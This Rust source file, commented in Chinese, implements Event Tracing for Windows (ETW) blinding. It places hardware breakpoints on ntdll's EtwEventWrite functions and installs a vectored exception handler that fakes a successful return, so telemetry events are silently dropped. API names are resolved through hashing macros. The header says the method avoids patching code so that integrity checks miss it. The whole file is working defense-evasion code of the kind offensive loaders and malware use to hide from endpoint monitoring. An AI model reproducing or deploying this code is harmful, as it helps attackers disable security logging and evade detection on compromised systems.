//! ETW 屏蔽 —— 硬件断点 + VEH 方案
//!
//! 不修改任何代码字节，所以 .text 完整性校验、页属性检查都看不出问题。
//!
//! 关于监视点：NtTraceEvent 是 syscall stub，EtwEventWrite 内部直接内联
//! `mov eax, SSN; syscall`，并不经过它。所以断点必须打在 EtwEventWrite*
//! 这些真正的函数入口上。x64 有 4 个调试寄存器，正好覆盖主要入口。
//!
//! 原理：
//!   1. 取 ntdll 里各 EtwEventWrite* 的真实地址
//!   2. 分别填进 DR0..DR3，DR7 里为每个寄存器打开执行断点
//!   3. 每次执行到这些入口，CPU 抛 EXCEPTION_SINGLE_STEP
//!   4. VEH 里把 RAX 置 0（STATUS_SUCCESS），RIP 改成栈上的返回地址，
//!      等于「调用成功返回，但没有真的写事件」
//!
//! 限制：
//!   - 硬件断点按线程生效，只能覆盖设置过的线程
//!   - 总共 4 个调试寄存器，用满
//!   - VEH 本身可以被枚举检测

use crate::sys;
use std::ffi::c_void;
use std::sync::atomic::{AtomicUsize, Ordering};

/// 被监视的地址，索引对应 DR0..DR3（0 表示该槽未用）
static WATCH: [AtomicUsize; 4] = [
    AtomicUsize::new(0),
    AtomicUsize::new(0),
    AtomicUsize::new(0),
    AtomicUsize::new(0),
];
/// VEH 句柄
static HANDLER: AtomicUsize = AtomicUsize::new(0);
/// 命中次数（诊断用）
static HIT_COUNT: AtomicUsize = AtomicUsize::new(0);

/// 判断 rip 是否命中某个监视点
fn hit_slot(rip: u64) -> Option<usize> {
    for (index, address) in WATCH.iter().enumerate() {
        let value = address.load(Ordering::Relaxed);
        if value != 0 && rip == value as u64 {
            return Some(index);
        }
    }
    None
}

/// 异常处理：命中断点时伪造成功返回
unsafe extern "system" fn handler(info: *mut sys::ExceptionPointers) -> i32 {
    if info.is_null() {
        return sys::EXCEPTION_CONTINUE_SEARCH;
    }
    let record = unsafe { (*info).exception_record };
    if record.is_null() || unsafe { (*record).code } != sys::EXCEPTION_SINGLE_STEP {
        return sys::EXCEPTION_CONTINUE_SEARCH;
    }
    let ctx = unsafe { (*info).context_record } as *mut sys::Context64;
    if ctx.is_null() {
        return sys::EXCEPTION_CONTINUE_SEARCH;
    }

    let rip = unsafe { (*ctx).rip };
    if hit_slot(rip).is_none() {
        return sys::EXCEPTION_CONTINUE_SEARCH;
    }

    // 模拟 `ret`：RIP = [RSP]，RSP += 8；返回 STATUS_SUCCESS
    unsafe {
        let rsp = (*ctx).rsp as *const u64;
        // 栈指针必须在用户空间范围内，否则读 [RSP] 会二次异常
        let sp = (*ctx).rsp;
        if sp < 0x10000 || sp > 0x0000_7FFF_FFFF_FFFF {
            return sys::EXCEPTION_CONTINUE_SEARCH;
        }
        let ret = *rsp;
        // 返回地址必须是可执行区间的合理值（简单校验：非零、不在栈区）
        if ret == 0 || (ret > 0x10000 && ret < 0x0000_0001_0000_0000) {
            // 可疑地址，交回系统处理，避免跳飞
            return sys::EXCEPTION_CONTINUE_SEARCH;
        }
        (*ctx).rip = ret;
        (*ctx).rsp = sp.wrapping_add(8);
        (*ctx).rax = 0;
    }
    HIT_COUNT.fetch_add(1, Ordering::Relaxed);
    sys::EXCEPTION_CONTINUE_EXECUTION
}

/// 当前命中次数
pub fn hit_count() -> usize {
    HIT_COUNT.load(Ordering::Relaxed)
}

/// 给指定线程挂断点
fn arm_thread(h_thread: *mut c_void) -> bool {
    diag!("arm: 进入");
    let _resolved = crate::api::resolve(mh!("kernel32.dll"), fh!("GetThreadId")).is_some();
    diag!(&format!("arm: GetThreadId 解析 = {}", _resolved));
    diag!(&format!("arm: h_thread=0x{:X}", h_thread as usize));
    let tid = unsafe { crate::dynapi::get_thread_id()(h_thread) };
    diag!(&format!("arm: GetThreadId 返回 {}", tid));
    let is_self = tid == unsafe { crate::dynapi::get_current_thread_id()() };
    if !is_self && unsafe { crate::dynapi::suspend_thread()(h_thread) } == u32::MAX {
        diag!("arm: SuspendThread 失败");
        return false;
    }

    diag!(&format!("arm: tid={} is_self={}", tid, is_self));
    let mut ctx: sys::Context64 = unsafe { std::mem::zeroed() };
    ctx.context_flags = sys::CONTEXT_DEBUG_REGISTERS_AMD64 | sys::CONTEXT_CONTROL;
    diag!("arm: 调 GetThreadContext");
    if unsafe { crate::dynapi::get_thread_context()(h_thread, &mut ctx as *mut _ as *mut c_void) } == 0 {
        diag!("arm: GetThreadContext 失败");
        if !is_self {
            unsafe { crate::dynapi::resume_thread()(h_thread) };
        }
        return false;
    }

    // 填 DR0..DR3，并只为实际用到的槽打开 L 位
    let mut dr = [ctx.dr0, ctx.dr1, ctx.dr2, ctx.dr3];
    // 清掉 L0..L3 与所有 RW/LEN 配置位（16..32），保留其余
    let mut dr7 = ctx.dr7 & 0xFFFF_FFFF_0000_0000u64;
    let mut used = 0;
    for slot in 0..4 {
        let address = WATCH[slot].load(Ordering::Relaxed);
        if address == 0 {
            dr[slot] = 0;
            continue;
        }
        dr[slot] = address as u64;
        dr7 |= 1u64 << slot; // L{slot} = 1，本地启用
        used += 1;
    }
    if used == 0 {
        diag!("arm: 没有可用的监视点");
        if !is_self {
            unsafe { crate::dynapi::resume_thread()(h_thread) };
        }
        return false;
    }

    ctx.dr0 = dr[0];
    ctx.dr1 = dr[1];
    ctx.dr2 = dr[2];
    ctx.dr3 = dr[3];
    ctx.dr7 = dr7;
    ctx.context_flags = sys::CONTEXT_DEBUG_REGISTERS_AMD64 | sys::CONTEXT_CONTROL;

    diag!(&format!("arm: dr0=0x{:X} dr7=0x{:X} used={}", dr[0], dr7, used));
    diag!("arm: 调 SetThreadContext");
    let ok = unsafe { crate::dynapi::set_thread_context()(h_thread, &ctx as *const _ as *const c_void) } != 0;
    if !ok {
        diag!("arm: SetThreadContext 失败");
    }

    if !is_self {
        unsafe { crate::dynapi::resume_thread()(h_thread) };
    }
    ok
}

/// 启用 ETW 屏蔽，给当前线程挂断点
pub fn enable() -> bool {
    // 用 EtwEventWrite* 真实函数入口；NtTraceEvent 是 syscall stub，内联调用不经过它
    let mut armed = 0;
    if let Some(a) = crate::api::resolve(mh!("ntdll.dll"), fh!("EtwEventWrite")) {
        WATCH[0].store(a, Ordering::Relaxed);
        armed += 1;
    }
    if let Some(a) = crate::api::resolve(mh!("ntdll.dll"), fh!("EtwEventWriteFull")) {
        WATCH[1].store(a, Ordering::Relaxed);
        armed += 1;
    }
    if let Some(a) = crate::api::resolve(mh!("ntdll.dll"), fh!("EtwEventWriteString")) {
        WATCH[2].store(a, Ordering::Relaxed);
        armed += 1;
    }
    if let Some(a) = crate::api::resolve(mh!("ntdll.dll"), fh!("EtwEventWriteEx")) {
        WATCH[3].store(a, Ordering::Relaxed);
        armed += 1;
    }
    if armed == 0 {
        diag!("找不到任何 EtwEventWrite 入口");
        return false;
    }
    diag!(&format!("已布置 {} 个监视点", armed));

    diag!(&format!("enable: 准备安装 VEH, HANDLER={}", HANDLER.load(Ordering::Relaxed)));
    if HANDLER.load(Ordering::Relaxed) == 0 {
        let handle = unsafe { crate::dynapi::add_vectored_exception_handler()(1, handler) };
        diag!(&format!("enable: AddVectoredExceptionHandler 返回 {:?}", handle));
        if handle.is_null() {
            diag!("AddVectoredExceptionHandler 失败");
            return false;
        }
        HANDLER.store(handle as usize, Ordering::Relaxed);
        diag!("VEH 已安装");
    }

    // 用 OpenThread 拿真实句柄：
    // GetCurrentThread 返回的是伪句柄 -2，GetThreadId(-2) 会失败，
    // 导致 is_self 判断错误，进而对伪句柄 SuspendThread/GetThreadContext。
    let tid = unsafe { crate::dynapi::get_current_thread_id()() };
    diag!(&format!("enable: tid={} OpenThread 解析={}",
        tid, crate::api::resolve(mh!("kernel32.dll"), fh!("OpenThread")).is_some()));
    let thread = unsafe {
        // 必须带 THREAD_QUERY_INFORMATION(0x40)，
        // 否则 GetThreadId 返回 0，is_self 判断失败，
        // 会对当前线程调 SuspendThread 导致死锁
        crate::dynapi::open_thread()(
            0x0002 | 0x0008 | 0x0010 | 0x0040,
            0,
            tid,
        )
    };
    diag!(&format!("enable: OpenThread 返回 0x{:X}", thread as usize));
    if thread.is_null() || thread as isize == -1 {
        diag!("enable: OpenThread 失败");
        return false;
    }
    // 诊断：PPR_ETW_NOARM=1 时只装 VEH 不挂断点
    if std::env::var_os("PPR_ETW_NOARM").is_some() {
        diag!("enable: 跳过 arm_thread（诊断模式）");
        unsafe { let _ = crate::dynapi::close_handle()(thread); }
        return true;
    }
    let result = arm_thread(thread);
    diag!(&format!("enable: arm_thread 结果 = {}", result));
    unsafe {
        let _ = crate::dynapi::close_handle()(thread);
    }
    result
}

/// 关闭：移除 VEH，清除断点
pub fn disable() {
    for slot in WATCH.iter() {
        slot.store(0, Ordering::Relaxed);
    }

    unsafe {
        let tid = crate::dynapi::get_current_thread_id()();
        let thread = crate::dynapi::open_thread()(0x0002 | 0x0008 | 0x0010 | 0x0040, 0, tid);
        if !thread.is_null() && thread as isize != -1 {
            let mut ctx: sys::Context64 = std::mem::zeroed();
            ctx.context_flags = sys::CONTEXT_DEBUG_REGISTERS_AMD64 | sys::CONTEXT_CONTROL;
            if crate::dynapi::get_thread_context()(thread, &mut ctx as *mut _ as *mut c_void) != 0 {
                ctx.dr0 = 0;
                ctx.dr1 = 0;
                ctx.dr2 = 0;
                ctx.dr3 = 0;
                ctx.dr7 = 0;
                crate::dynapi::set_thread_context()(thread, &ctx as *const _ as *const c_void);
            }
            let _ = crate::dynapi::close_handle()(thread);
        }
    }

    let handle = HANDLER.swap(0, Ordering::Relaxed);
    if handle != 0 {
        unsafe {
            crate::dynapi::remove_vectored_exception_handler()(handle as *mut c_void);
        }
    }
}
